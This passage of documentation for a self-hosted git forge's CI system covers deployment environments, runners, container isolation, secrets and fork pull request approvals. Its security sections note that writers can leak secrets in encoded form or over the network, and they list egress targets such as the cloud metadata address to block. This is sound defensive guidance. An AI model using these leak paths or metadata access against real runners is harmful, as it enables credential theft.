2. **Branches and tags.** Two lists of patterns, as in `on.push`. The Run's ref must match the list of its own kind. A
   pull request's Run and a merge queue's are neither, so they can only use an environment without this rule. A ref that
   isn't allowed fails the Job. A new environment allows the default branch only.
3. **Required reviewers.** Up to 6 users and teams. One approval is enough, and one rejection fails the Job. A reviewer
   needs read access, checked when they decide, and a team counts only in the organization that owns the repository. If
   deleting accounts empties the list, the environment stays closed until an administrator adds a reviewer.
4. **Wait timer.** Up to 43,200 minutes (30 days) from the moment the Job got here. An approval doesn't shorten it.

Two switches are both off in a new environment:

- **The person who started a Run can't approve it.** Everyone who started or re-ran it counts, also when a Workflow
  token dispatched it. For a reopened pull request, that is whoever reopened it, its author, and the account an
  [imported author](./repo-import.md) is matched to.
- **Administrators can deploy without review.** This also skips the timer but never the branch rule. Such a deployment
  is marked in the history and recorded in the audit log as `ci_environment.bypass`.

The rules are read when they are applied, so tightening an environment covers Jobs that already wait. A Job that has
passed and is `queued` keeps its pass: cancel its Run to stop it.

A [settings file](./settings-file.md) copies environments and their rules to another repository, without their secrets.

### Waiting and deciding

A held Job is `waiting`, and so is its Run once nothing else in it is queued or running. It holds no runner and doesn't
count towards the concurrent or queued Runs. A Run that resumes may take the repository one over
`ci.max_concurrent_runs_per_repo` for a moment. The commit status stays `pending` with "Waiting for review: production"
or "Waiting until 14:30 UTC", so a required check waits too.

Reviewers get a `deployment_review` [notification](./notifications.md) and decide on the Run page, with an optional
comment. **One decision covers every Job of the Run that uses the environment**, and a re-run asks again. Only a
signed-in session can decide. There is no API route, and access tokens and the Workflow token are refused. A token
stored as a secret would let a Workflow approve itself
([ADR 0014](./adr/0014-a-deployment-waits-like-a-fork-run-and-only-a-session-approves-it.md)).

- When a newer Run of the same Workflow and ref reaches the environment, older ones that still wait there are cancelled
  as "Superseded by run #N". Runs started by hand (`workflow_dispatch`) are left alone, and so is a re-run of an older
  Run, which is how you roll back.
- On a [private branch](#private-branches), a reviewer who isn't invited is not asked and can't decide. The waiting Run
  says how many of the reviewers that is.
- A Job nobody decided on for 30 days is cancelled as "nobody reviewed it".
- Deleting an environment cancels the Jobs that wait for it or are queued for it.
- Timers are checked every 15 seconds.

### Deploy history

**Environments** on the Actions tab lists what is live in each environment and what is on its way.
`/{owner}/{repo}/actions/environments/{name}` lists every deployment, 20 a page, with its Run, commit, who approved it
and their comment. A deployment is a Job that reached its environment, and the live one is the last that succeeded.
Everyone who can read the repository sees both pages. Rules and secret names are only in the settings, and a waiting Run
names the reviewers to writers only. The history of a deleted environment can still be opened from its Runs.

## Limits

50 Jobs per Run after matrix expansion and 200 Steps per Run; a matrix over the Job limit fails with the count. A matrix
may have up to 20 axes, and 1,000 `include` and `exclude` entries and their keys together. A Workflow file may have up
to 4 MiB with its YAML aliases expanded.

Jobs and Steps that come from actions and called Workflows count too. Calls go 4 Workflows deep, the caller's own
included, and 5 actions deep, and a Run uses at most 20 different sources. One source may have 50 MiB, as downloaded and
as unpacked (`ci.max_action_bytes`), and everything a Run fetches has 2 minutes.

A Job may have 5 [caches](#dependency-cache) and 1 MiB of [outputs](#outputs). Logs and artifacts have their own limits,
listed under [Logs and artifacts](#logs-and-artifacts).

## Not supported

Each of these fails the parse with the file, line and key, as does any key not listed above:

`pull_request_target`, `continue-on-error`, Node and container [actions](#actions), and `uses` with an expression.

`GITHUB_ENV` and `GITHUB_STEP_SUMMARY` are not set, so a Step cannot change the environment of the next one: pass an
[output](#outputs). `steps.<id>.outcome`, `fromJSON` and the `runner` context fail the parse.

**Actions written for GitHub** mostly do not run unchanged. Most are Node actions, and many composite ones read
`runner.os` or `runner.temp`, or call a Node action. One that only writes to `GITHUB_ENV` or `GITHUB_STEP_SUMMARY` works
when the calling Step or its Job sets that variable to `/dev/null`. What it writes there is lost. Other differences:

- A bare `owner/repo` is a repository on this Instance.
- `./` in an action or a called file means that file's own repository, where GitHub reads an action's `./` from the
  checkout.
- An unknown or missing input fails the Run, where GitHub lets it pass.

`actions/checkout` and `actions/cache` are not needed: every Job starts with its checkout, and `cache:` is a key of the
Job. So is `artifacts:`, in place of `actions/upload-artifact`. An artifact `name` can use `${{ matrix.* }}`; the runner
interpolates it before the upload.

Job names must be unique in a Run. These fail the parse with the line of the Job:

- two Jobs with the same `name:`
- a Job id equal to another Job's `name:`
- duplicate matrix values or `include` entries

## Runners

Workflow code runs only in a container started by a `cz-runner` process
([ADR 0003](./adr/0003-workflow-code-runs-only-on-runners-in-containers.md)). The server has no Docker access and never
connects to a Runner. The runner polls over outbound HTTPS, so a runner behind NAT needs no inbound port.

### Registering a runner

Where a runner is created depends on what it serves:

- the instance: a superadmin creates it at `/admin/runners`
- a single repository: a repository admin creates it under Settings, Runners
- an organization: an organization owner creates it under `/orgs/{org}/settings`, CI/CD

**New runner** shows a one-time registration token (`czreg_…`, valid 7 days, stored hashed) and the command to run on
the runner host:

```sh
cz-runner register --server https://git.example.com --token czreg_… --labels linux,docker \
  --image linux=ubuntu:24.04 --allowed-image 'golang:*'
cz-runner run
```

`register` trades the token for a long-lived runner token (`czrun_…`, stored hashed on the server) and writes
`<user config dir>/cz-runner/config.yaml` with mode 0600 (`--config` picks another path). Revoking a runner takes effect
on its next request. A Job it is running then fails as "runner lost".

| Config key       | Meaning                                                                                                            |
| ---------------- | ------------------------------------------------------------------------------------------------------------------ |
| `server`         | Cloudzilla base URL                                                                                                |
| `labels`         | Matched against a Job's `runs-on`: a runner takes a Job only if it holds every label the Job lists                 |
| `images`         | Label to the image a Job with that label runs in when its workflow names no `container`                            |
| `allowed_images` | Images a workflow's `container:` may name; a trailing `*` matches a prefix. Empty allows any. `images` always pass |

A refused image fails the Job with `image "…" is not in this runner's allowed_images`. A repository runner only claims
that repository's Jobs. An organization runner claims Jobs of repositories the organization owns (never a user's
repository, even one the owner made). An instance runner claims any. A Job whose labels match no runner stays `queued`
(and is cancelled as "no runner" after 24 hours).

`cz-runner run` flags: `--cpus` (default 2), `--memory` (4g, also the swap limit), `--pids-limit` (512), `--user`
(1000:1000, never root), `--docker` (the CLI to run), `--once`. A runner takes one Job at a time; run several for
parallelism. Build it with `make build-runner` (`dist/cz-runner`, a static binary).

### What runs, and how

For each Job the runner:

1. creates a network and a volume named `cz-job-<id>`
2. clones the Job's commit with go-git into a host temp directory using the per-job token
3. creates one container named `cz-job-<id>`
4. copies the checkout into its volume
5. starts it idling (`sleep`)

Each Step then runs as a `docker exec` into that container, so tools a Step installs are still there in the next. The
container, volume and network are removed when the Job ends, and when the runner stops on `SIGINT` or `SIGTERM`. A Step
sees the checkout at `/workspace/src` (`GITHUB_WORKSPACE`, the default working directory) and `HOME=/workspace/home`. A
Step's environment and script never appear in `docker exec` arguments, where any local user could read them with `ps`.
The runner writes each to a `0600` file under `/workspace/home/.cz-step` over stdin, and the Step sources and deletes
them.

The Job's container gets exactly these flags and nothing a workflow says can change them:

```
--privileged=false --cap-drop=ALL --security-opt=no-new-privileges --user=1000:1000
--cpus=2 --memory=4g --memory-swap=4g --pids-limit=512 --network=cz-job-<id> --volume=cz-job-<id>:/workspace
```

`docker exec` inherits the user, limits, network and volume and is given only `--workdir` and `--env`. No host path is
mounted and the Docker socket is never passed in. The image, `env` names, `working-directory` and `shell` are validated
before anything starts. An image beginning with `-` or containing spaces, a working directory outside the workspace, or
a shell other than `sh` or `bash` fails the Step. Step `if`, `env`, `run`, `working-directory` and `${{ }}` are
evaluated on the runner. A Step's `timeout-minutes` kills the processes it started (the Job continues, so `if: always()`
Steps still run); the Job timeout removes the container.

### Services on the runner

Each service is a container named `cz-job-<id>-<name>` on the Job's own network, where its name is an alias. Nothing is
published on the host. It gets the flags above without the volume, and `docker run` reads its `env` from a `0600` file.
That file and the login for a private image are in `<config file>.credentials/` while docker reads them. The runner
clears the directory when it starts, and needs to be able to write beside its config file.

| Flag of `cz-runner run` | Default | Meaning                                                                                                                                                                    |
| ----------------------- | ------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `--service-user`        | `job`   | `job` runs services as `--user`; `image` as the image's own user, with the capabilities `CHOWN`, `DAC_OVERRIDE`, `FOWNER`, `SETGID` and `SETUID` and nothing else loosened |
| `--service-cpus`        | `1`     | CPU limit of each service, on top of the Job's                                                                                                                             |
| `--service-memory`      | `1g`    | Memory limit of each service, on top of the Job's                                                                                                                          |

So a Job with 5 services can use 7 CPUs and 9 GiB with the defaults. Services, their anonymous volumes and the images
pulled with `credentials` go when the Job ends, however it ends. The sweep described under
[Operator hardening](#operator-hardening) removes what a killed runner left.

### Operating a runner

- **Several runners.** A runner takes one Job at a time; start more processes, with the same or different labels, for
  parallelism. Give a Job's `runs-on` the labels only the right runners hold (`gpu`, `arm64`) to steer it.
- **Revoking.** Revoke a runner from the same page that registered it; its next request is refused and any Job it holds
  fails as "runner lost". Revoke a runner you no longer trust before anything else.
- **Upgrading.** Stop the runner (`SIGTERM` removes its containers), replace the binary, start it. Its Job is lost and
  can be re-run. A runner tells the server which protocol it speaks. One older than the Workflow token never gets a Job
  that uses `services`, `cache`, `outputs`, a Step `id`, `permissions`, `github.server_url`, an expression in
  `working-directory` or the token. An action or `GITHUB_PATH` needs protocol 3. Until then the Job stays `queued` and
  its page says that it needs a newer `cz-runner`.
- **Disk.** Each Job's checkout and volume are removed when it ends; `docker system prune` on the host clears images
  nobody uses.
- **Repo runners.** A repository runner claims only that repository's Jobs, so a repository with sensitive builds can
  have a host of its own. An organization runner does the same for all of one organization's repositories; deleting the
  organization removes it.

### Runner protocol

All calls are `POST`, JSON, with `Authorization: Bearer <token>`. Types are in `internal/ci/runnerapi`.

| Endpoint                                 | Token        | Effect                                                                                                     |
| ---------------------------------------- | ------------ | ---------------------------------------------------------------------------------------------------------- |
| `/api/runner/register`                   | registration | One-time: returns the runner token                                                                         |
| `/api/runner/claim?wait=<s>`             | runner       | Long poll (at most 30 s). `200` with a `JobSpec` and a per-job token, or `204`                             |
| `/api/runner/jobs/{id}/heartbeat`        | runner       | Renews the 60 s lease; `continue: false` means stop (cancelled)                                            |
| `/api/runner/jobs/{id}/steps/{position}` | runner       | `running`, `success`, `failure` or `skipped`                                                               |
| `/api/runner/jobs/{id}/finish`           | runner       | `success`, `failure` or `cancelled`, the outputs and the environment's `url`; `409` once the Job has ended |
| `/api/runner/jobs/{id}/log`              | per-job      | Text body of whole lines; `?seq=<n>&step=<position>`. See below                                            |
| `/api/runner/jobs/{id}/artifacts`        | per-job      | Zip body; `?name=<name>`. See below                                                                        |
| `/api/runner/jobs/{id}/cache/restore`    | per-job      | `200` with the archive and its key in `X-Cache-Key`, or `204` on a miss                                    |
| `/api/runner/jobs/{id}/actions/{index}`  | per-job      | A gzipped tar of the source that action `index` of the Job uses                                            |
| `/api/runner/jobs/{id}/cache`            | per-job      | Archive body; `?key=<key>&version=<hash>`. `saved: false` if the key exists                                |

A runner may touch only a Job it holds (`403` otherwise). A Job with no heartbeat for 60 s fails as "runner lost" and
its Run fails; the sweep runs every 15 s. The runner sends a heartbeat every 10 s.

The per-job token (`czj_…`) is minted at claim and stored hashed on the Job. It is read-only, bound to that Job's
repository, and valid for `git-upload-pack` over HTTP Basic and nothing else. A push is `403`, another repository `404`,
and any user API `401`. It stops working the moment the Job leaves `running`. The runner never passes it into a Step.

The log, artifact and cache endpoints take this token for their own Job only: `403` for another Job, `401` once the Job
has left `running`. The runner therefore posts the artifacts before it reports the Job finished. They are not JSON: the
log body is text, the artifact body is a zip and a cache is a gzipped tar.

## Security model

Workflow code is whatever its author pushed, and a pull request proposes more. It runs only on a Runner, in a
non-privileged container, never in the server process and never with the Instance's credentials
([ADR 0003](./adr/0003-workflow-code-runs-only-on-runners-in-containers.md)). The container flags are listed under
[What runs, and how](#what-runs-and-how). Egress is not filtered by Cloudzilla; see
[Operator hardening](#operator-hardening).

### Secrets

A repository admin (`CanManage`) stores secrets under Settings, CI/CD. A name is letters, digits and underscores, not
starting with a digit, up to 100 characters. A value is 1 byte to 16 KiB, and a repository holds 100 secrets. Values are
sealed with `security.secret_key` (the same box and per-purpose key derivation as mirror tokens). They are write-only in
the UI, and saving one is refused while the key is not set.

An organization owner stores secrets for every repository of the organization under `/orgs/{org}/settings`, CI/CD, with
the same name rules, sealing and limits (100 per organization). A repository's own secret beats an organization secret
of the same name, so a repository can override a shared value. The repository's settings list the inherited names
read-only ("from organization"). The organization is read at claim time. A repository moved to another organization
therefore takes that one's secrets from its next Job, and a user's repository gets none.

An [environment](#environments) has secrets of its own (100, with the same rules). Only a Job that names the environment
gets them, and only after its rules have passed. They beat a repository or organization secret of the same name.

A Job reads a secret as `${{ secrets.NAME }}`, resolved on the runner. The server sends the values with the claim, only
for the Job's repository (its own, its organization's and its environment's). It never sends them for a fork Run, not
even an approved one. The runner and then the server mask a value in the log (the exact text, its base64 form and its
URL-encoded form). A secret that contains a newline is also masked line by line (each line, with its base64 and
URL-encoded forms). A log chunk that ends mid-secret therefore cannot reveal a line. Lines shorter than 4 characters are
not masked on their own, as they would redact ordinary output.

**A writer can read a secret.** Anyone who can push a branch or open a pull request from a branch of the same repository
runs a workflow of their own with the repository's secrets. They can therefore print one in a form the masker does not
know (reversed, split, hex-encoded, sent over the network). Treat a secret as readable by every writer, and give each
secret the least privilege it needs. Keep production credentials in an environment with required reviewers or allowed
branches. An environment without rules protects nothing: every writer can name it. One that allows only `main` is as
strong as the protection of `main`.

Do not echo a secret or paste it into a command line, where it is also visible to every process in the container. Pass
it to the one Step that needs it through `env`:

```yaml
steps:
  # Wrong: the value is inlined into the script and into the log line that echoes it.
  - run: curl -H "Authorization: Bearer ${{ secrets.DEPLOY_TOKEN }}" https://deploy.example.com
  # Right: the Step sees an environment variable and the script never contains the value.
  - run: curl -H "Authorization: Bearer $DEPLOY_TOKEN" https://deploy.example.com
    env:
      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
```

### Publishing a generic package from a Job

Give the Job `packages: write` and send its [Workflow token](#the-workflow-token) with `curl`:

```yaml
jobs:
  publish:
    runs-on: linux
    permissions:
      contents: read
      packages: write
    steps:
      - run: |
          curl -fsS -u "ci:$TOKEN" -T app.tar.gz \
            "$GITHUB_SERVER_URL/api/v1/repos/$GITHUB_REPOSITORY/packages/generic/app/$VERSION/app.tar.gz"
        env:
          TOKEN: ${{ github.token }}
          VERSION: ${{ github.ref_name }}
```

See [api-reference](./api-reference.md#packages) and [package-registry](./package-registry.md).

The token does not reach the container registry. For images, create a personal access token with `packages:write` and
store it as a secret. A writer can read a secret (see above), so use a token of a user who may only write the
repositories it has to. A Job container has no Docker daemon, so `docker push` is not possible; use `crane` or `skopeo`.

### Pull requests from this repository

A Run of a pull request from the same repository gets secrets only when its commit is the tip of the head branch at that
moment. Otherwise it is treated like a [fork's](#fork-pull-requests): it waits for approval and gets no secrets. This
happens when the branch was deleted before the Run was created. When two pushes follow each other quickly, the first can
stay without a Run, because only the newer one is at the tip.

A Run with secrets can't be re-run when the head of its pull request isn't a branch name, and its queued Jobs never
start. Only a pull request from an older version can have such a head. Open a new pull request from a branch instead.

### Fork pull requests

A pull request whose head repository differs from its base creates a `waiting` Run: its Workflow file is stored but
nothing runs. A writer approves it from the Run page or the pull request Checks tab (**Approve**). Read the Workflow
file in the pull request first, because approving runs that code on your runners. Every new push to the pull request
makes a new Run that waits again, so approving version 1 never covers version 2. The approval box also lists the
[actions and called Workflows](#actions) of the Run and marks those the pull request changes. Nothing is fetched from
another host before the approval, unless the fork's `.cloudzilla/workflows/` and `.cloudzilla/actions/` are the same as
the base branch's. An approved fork Run gets no secrets. Its [Workflow token](#the-workflow-token) only reads the base
repository, for as long as the pull request's author can read it too. A reader never sees **Approve**, and being an
[approved contributor](./contributions.md#approved-contributors) spares nobody the approval.

A writer who adds a fork's pull request to a [merge queue](./merge-queue.md#pull-requests-from-a-fork) on its page
approves the Runs of that commit there. They get no secrets and a token that only reads, too.

A fork pull request is a [cross-repository pull request](./pr-merge.md#pull-requests-from-a-fork). Its Run belongs to
the base repository, but the commit lives in the head repository. The Job's clone URL and its per-job token therefore
point at the fork (the token fetches that one repository, never the base). If the fork is deleted before the Job claims,
the clone falls back to the base, which holds a copy of the commit. A push to the fork's head branch creates the next
waiting Run.

A pull request can let the base's writers push to the fork ([edits by maintainers](./pr-merge.md#edits-by-maintainers)).
The fork's Runs get the fork's secrets, so these limits apply:

- Their push starts no Run in the fork. In the base it creates a waiting Run, like any other push.
- A pull request inside the fork starts no Run while its head is a commit that they pushed, whoever opens or reopens it.
  Anybody who reads the fork can open one. `maintainer_commits` records these commits before the branch moves. The next
  push by somebody who can write to the fork starts Runs again.
- Their push is refused when it changes `.cloudzilla/workflows/`, `.cloudzilla/actions/` or an action file. It is
  accepted when all of these files become the same as on the base branch, so that **Update branch** works.

**Accepted:** the next push by somebody who can write to the fork starts a Run there, with the fork's secrets. That Run
uses the code the maintainers pushed, and the base branch's Workflow files if they brought them in. So turn the switch
on only for a base whose writers you trust with those secrets. Keep the secrets in an [environment](#environments) that
doesn't allow the branch if you don't.

### Claim polling

A waiting claim looks for a Job after 1 s, then 2 s, 4 s and every 5 s. An idle runner is therefore cheap, and a new Job
starts within 5 s. The route has no write deadline, so the 25 s wait never hits the server's `write_timeout`. The server
writes a runner's `last_contact_at` at most every 5 s. A claim builds the Job's spec in the same transaction, so a
failure leaves the Job `queued` for the next poll.

### Private branches

A Run of a [private branch](./private-branches.md), and a Run of a private pull request, is shown to those who see that
branch or pull request. For everybody else its number answers like one that isn't used: the page, the API, the log, its
search and the artifacts. The Run list, its filters, the environments and their history leave it out.

- **It follows the branch.** Making a branch private hides its earlier Runs, and making it visible shows them. A Run of
  a pull request follows the pull request, so it stays hidden until somebody reveals a closed one. When the branch was
  deleted, its Runs stay with the people on its list.
- **Tokens.** Both of a Job's tokens see what everybody sees, the private branches on its own Run's invite list, and the
  Run's own commit. A Job of a visible branch can't fetch a private branch, or a commit of it by its SHA.
- **Commit statuses** are shown for a commit the viewer sees. A private Run may have reported one on a commit that is
  also on a visible branch. Others then see the status without the link to the Run. In a repository that ever had a
  private branch, posting a status to a commit you don't see, or one that isn't there, is `404`.
- **Required checks** work as on any pull request.
- **Webhooks.** `workflow_run` isn't sent for a private Run.
- **Packages.** A Package that a private branch's Run publishes is as visible as its Linked Repository, like every other
  one. Limit the publishing Job with `if: github.ref == 'refs/heads/main'` when that shows too much.

## Logs and artifacts

**Logs.** While a Step runs the runner posts its output every second, or sooner at 256 KiB, as chunks of whole lines.
Each chunk carries a sequence number `seq` chosen by the runner, so a retried POST is stored once, and the Step it
belongs to. The server assigns the line offsets, stores the chunk as an object and then its row, and records the Step's
line range. A chunk may be up to 1 MiB. The runner masks secret values (exact, base64 and URL-encoded forms) before it
posts. The server masks the repo's secret values again, so a runner that skips it still can't store one. A single-line
secret that the Job prints split over two lines is not masked.

A Job's log is capped at `ci.max_log_bytes` (20 MiB). The chunk that crosses it is cut at a line boundary and ends with
one line, `[log truncated: this Job reached the 20 MiB limit (ci.max_log_bytes)]`. Later chunks are dropped, and the
reply tells the runner to stop sending.

**Reading a log.**

| Endpoint                                                                       | Returns                                                                                      |
| ------------------------------------------------------------------------------ | -------------------------------------------------------------------------------------------- |
| `GET /api/v1/repos/{owner}/{repo}/actions/runs/{number}/jobs/{id}/logs`        | JSON `{offset, next_offset, total_lines, truncated, complete, lines}`; `?offset=` `?limit=`  |
| `GET /{owner}/{repo}/actions/runs/{number}/jobs/{id}/log`                      | The whole log as a `text/plain` download                                                     |
| `GET /api/v1/repos/{owner}/{repo}/actions/runs/{number}/artifacts`             | JSON list with `download_url`                                                                |
| `GET /{owner}/{repo}/actions/runs/{number}/artifacts/{artifact id}`            | The artifact's zip as a download                                                             |
| `GET /api/v1/repos/{owner}/{repo}/actions/runs/{number}/jobs/{id}/logs/search` | JSON `{matches: [{line, snippet}], total, capped}`; `?q=` `?case=1` `?limit=` (at most 1000) |

`limit` defaults to 1000 lines and is at most 5000. A reader polls with `offset=<next_offset>` until `complete` is true
and a page comes back empty. Everything needs `CanRead` on every request. A viewer who can't read the repo gets the same
`404` as for a repo that doesn't exist. That is `repo not found` from the JSON API, and an empty-bodied `404` on the
downloads.

**Artifacts.** A Job's `artifacts:` list names paths in the checkout. After the Steps, whether or not the Job passed,
the runner copies each path out of the Job's container. It rewrites the path as a zip and uploads it. The zip has
directories and regular files only: a symlink would point out of the archive when unpacked. A path that does not exist,
or an upload the server refuses, fails the Job with a message naming the artifact. The archive is downloaded as
`<name>.zip`.

**The Job page** opens on the first 5,000 lines of the log. It loads earlier or later lines 1,000 at a time, never more
than 5,000 on the page. A link to a line past the window (`#L9204`) loads the window around it; Shift+click selects a
range (`#L10-L25`).

- **Search** covers the whole log, on the server (`logs/search`). The page's own copy is
  `/{owner}/{repo}/actions/runs/{number}/jobs/{id}/log-search`. The two share a limit of 60 requests a minute per
  client. It matches the text the page shows: colour codes are ignored and a line rewritten with `\r` counts only its
  last state. The scan stops at 1,000 matches. The browser may cache a finished Job's answer for a minute, never a
  running Job's.
- **Jump to failure** goes to the first line the page marks as an error in the Job's first failed Step. When none is
  marked, it goes to that Step's last line.
- **Timestamps** show when the server received the chunk holding the line, so the lines of one chunk (about a second of
  output) share a time. A Job whose chunks have expired shows none.
- **Colour** covers SGR foreground and background, bold, dim, italic and underline; 256-colour and 24-bit colours map to
  the nearest of the theme's. Every other escape sequence is dropped.

## Limits and retention

The `ci.*` keys and their defaults are in [configuration](./configuration.md). An artifact over `ci.max_artifact_bytes`
is refused with `413`, and one past `ci.max_artifacts_per_run`, counted per Run attempt, with `422`.

An hourly worker deletes expired chunks and artifacts. The Run, its Jobs and Steps, and commit statuses stay; a Job
whose chunks have expired reads as an empty log. Storage layout, deletion order and orphans are in
[Storage](./storage.md#ci-logs-and-artifacts).

### Operator hardening

The runner limits what a container can do on the host, not where it can connect. Block egress from the runner host's
Docker networks to what a Job must not reach:

- the cloud metadata address `169.254.169.254` and the rest of `169.254.0.0/16`;
- private ranges you do not want Jobs to touch (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`), except what builds
  need;
- the Cloudzilla server itself on any port but the HTTPS one the runner uses, and its database.

Run the runner as an unprivileged user in the `docker` group on a dedicated host. Access to the Docker socket is root on
that host, so do not share it with anything else. Keep the runner's config file private (it holds the runner token).
Every container, network and volume the runner creates carries the labels `cz.runner=<runner id>` and `cz.job=<job id>`.
After a crash or `kill -9`, the next `cz-runner run` removes the labelled leftovers it does not hold a Job for. It does
so when it starts, and again every 10 minutes. Give each runner its own config file, and so its own id: two runners
sharing one config on a host would remove each other's Jobs. A config written before `runner_id` existed labels with a
digest of its token instead. Resources created by an older runner carry no label and are removed by hand with
`docker rm -f`, `docker volume rm` and `docker network rm`.

`docker compose --profile runner up` starts a DEV ONLY runner against the host Docker socket (`Dockerfile.cz-runner`).
Set `CZ_RUNNER_TOKEN` to a registration token from `/admin/runners`. Set `CZ_SERVER_BASE_URL=http://cloudzilla:8080` on
the server so its clone URL resolves from the runner's container.

## Webhook and API

A `workflow_run` webhook fires once when a Run reaches a final status (success, failure or cancelled), after the status
is committed. It goes to hooks that list `workflow_run`. Existing hooks do not get it until someone adds it. The payload
and signing are in [webhooks](./webhooks.md#workflow_run). The endpoints (list, get, logs, cancel, re-run, dispatch) are
in the [API reference](./api-reference.md#workflow-runs). The `repo` and `repo:write` scopes they need are in
[access control](./access-control.md#token-scopes). From a terminal, [`cz run`](./cli.md#runs) lists, watches, re-runs
and cancels Runs, and [`cz workflow run`](./cli.md#starting-a-workflow) dispatches one.

A Run that ends in `failure` also sends a `run_failed` [notification](./notifications.md) to whoever triggered it and to
the repo's watchers who turned on "Failed runs in watched repositories". A cancelled Run sends none.

## Troubleshooting

| Symptom                                            | Cause and fix                                                                                                                                                                                   |
| -------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| A push made no Run                                 | The file is not under `.cloudzilla/workflows/` with a `.yml` or `.yaml` extension, its `on` does not match the ref, CI is off for the repository or the Instance, or the repository is archived |
| A Run failed at once with no Jobs                  | The Workflow does not parse: the Run page shows the file, line and key. A key under [Not supported](#not-supported) is the usual cause                                                          |
| "Its actions could not be loaded"                  | The message names the file, line and `uses`. The next rows have the usual reasons. **Re-run** tries again                                                                                       |
| "there is no repository … that this one may use"   | A bare name is a repository on this Instance. For github.com write the full `https://` address. For a private repository see [where they come from](#where-they-come-from)                      |
| "… is not in ci.allowed_action_sources"            | An operator has to add the outside repository to that setting                                                                                                                                   |
| "needs a full commit SHA"                          | Another owner's source, or one used in a Job with an environment. Copy the 40-character SHA of the release                                                                                      |
| `unknown context "runner"` in an action's file     | The action needs a part of GitHub that is [not supported](#not-supported)                                                                                                                       |
| Jobs stay `queued`                                 | No online runner holds every label in `runs-on`; the Run page names the missing label. Register one, or fix the label                                                                           |
| "This job needs a newer cz-runner"                 | Every online runner with the labels is too old for the keys the Job uses. Upgrade one ([Upgrading](#operating-a-runner))                                                                        |
| `403` from the API with the Workflow token         | Its `permissions` do not name what the call needs; the Job's log opens with the ones it has, and the answer names the missing one                                                               |
| `service "…" is unhealthy` or `exited with code`   | The service's last lines are in the Job's log. If it wants root or cannot write its own files, start the runner with `--service-user=image`                                                     |
| "Connection refused" from a service                | Use its name and not `localhost`, and give it a health check so that Steps wait for it                                                                                                          |
| A cache never hits                                 | The log says why. Its key changes on every Run, its `path` is not where the tool writes, or the cache was saved on a sibling branch, which another branch cannot read                           |
| "No runner" after a day                            | The Job was queued 24 hours with no matching runner and was cancelled; re-run it once a runner exists                                                                                           |
| Job failed as "runner lost"                        | No heartbeat for 60 s: the runner stopped, lost its network or was revoked. Start it and re-run the failed Jobs                                                                                 |
| `image "…" is not in this runner's allowed_images` | The Workflow's `container:` is outside the runner's `allowed_images`; add it to the runner config or use an allowed image                                                                       |
| A Step cannot reach the network or a host          | Egress is the operator's firewall, not Cloudzilla's. Check the runner host's rules                                                                                                              |
| `secrets.NAME` is empty                            | The secret is not saved for this repository or its organization, or the Run is a fork Run, which never gets secrets                                                                             |
| Saving a secret is refused                         | `security.secret_key` is not set on the Instance                                                                                                                                                |
| "Waiting for review"                               | The Job's [environment](#environments) needs a reviewer. The Run page names them to writers                                                                                                     |
| "no environment named …"                           | The Job names an environment that doesn't exist. Create it under Settings, CI/CD, then re-run the Job                                                                                           |
| "… may not deploy to …"                            | The environment's branch and tag rules don't allow the Run's ref. A pull request's Run never matches them                                                                                       |
| A deployment has no link                           | The log says why its `url` was left out: another scheme than http or https, too long, or it held a secret                                                                                       |
| A pull request Run says "Approval required"        | It is a fork Run, or its commit wasn't the [tip of its branch](#pull-requests-from-this-repository); a writer approves it from the Run page or the Checks tab                                   |
| A log ends with `[log truncated: …]`               | The Job hit `ci.max_log_bytes`; raise it or print less                                                                                                                                          |
| An artifact will not download                      | It passed `ci.artifact_retention`, or the Job's path did not exist and the Job failed                                                                                                           |

## Known limitations

- **One Job container per Job.** Steps share it, so a tool one Step installs is there in the next, but a Job cannot run
  two Steps in different images. [Services](#services) are the exception: containers beside it, not for Steps.
